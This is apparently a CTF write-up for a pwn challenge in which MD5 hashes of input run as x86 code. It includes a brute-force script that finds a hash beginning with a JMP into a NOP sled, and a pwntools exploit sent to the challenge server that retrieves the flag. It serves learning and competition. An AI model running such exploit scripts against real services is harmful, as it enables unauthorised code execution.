## Challenge Description
>They said MD5 was broken. They said it was insecure. But they never said it could run.

>52.59.124.14:5010
---

## Analysis

### Binary Analysis

The binary is a 32-bit ELF executable that:
1. Accepts strings as input
2. Computes MD5 hash of each string
3. Stores MD5 hashes in executable memory at `0x40000000`
4. Executes the hashes as x86 machine code when you type "doit"

### Key Memory Layout

From decompiled `main()` function:
- **Hash buffer**: `0x40000000` (size: 0x640, executable)
- **NOP sled**: `0x41000000 - 0x41FFFFFF` (16MB filled with `0x90`)
- **Win gadget**: `0x41FFFFFA` contains `push <win_addr>; ret`

The `win()` function reads and prints `flag.txt`.

### Decompiled Code (Key Sections)

```c
local_1c = (code *)mmap((void *)0x40000000,0x640,7,0x100022,-1,0);
local_20 = mmap((void *)0x41000000,0x1000000,7,0x100022,-1,0);
memset(local_20,0x90,0x1000000);  // Fill with NOPs
```

## Solution Strategy

The challenge is to find a string whose MD5 hash starts with valid x86 instructions that:
1. Jump from `0x40000000` to the NOP sled at `0x41000000`
2. Slide through NOPs to the win gadget
3. Execute win() and get the flag

### Required Jump

- From: `0x40000000`
- To: `0x41000000` (or anywhere in NOP sled)
- After 5-byte JMP: `0x40000005`
- Required offset: `0x41000000 - 0x40000005 = 0x00FFFFFB`

We need an MD5 hash starting with: `E9 XX XX XX XX` (JMP rel32)
Where `XX XX XX XX` (little-endian) is an offset that lands in `[0x00FFFFFB, 0x01FFFFF5]`

### Brute Force Search

```python
def find_collision():
    for i in range(10000000):
        test_string = f"hashchain{i}".encode()
        md5_hash = hashlib.md5(test_string).digest()
        
        if md5_hash[0] == 0xe9:
            offset = struct.unpack('<i', md5_hash[1:5])[0]
            
            if 0x00FFFFFB <= offset <= 0x01FFFFF5:
                return test_string.decode()
```

## Solution

**Magic String**: `hashchain205380`

**MD5 Hash**: `e91361050119e19c9fb0be49bbfaa96e`

**Breakdown**:
- Bytes: `E9 13 61 05 01 ...`
- Instruction: `JMP 0x01056113`
- Landing address: `0x40000005 + 0x01056113 = 0x41056118`
- Result: Lands in NOP sled, slides to win gadget

## Exploitation

```python
from pwn import *

p = remote('52.59.124.14', 5010)
p.recvuntil(b'> ')
p.sendline(b'hashchain205380')
p.recvuntil(b'> ')
p.sendline(b'doit')
print(p.recvall().decode())
```

>ENO{h4sh_ch41n_jump_t0_v1ct0ry}`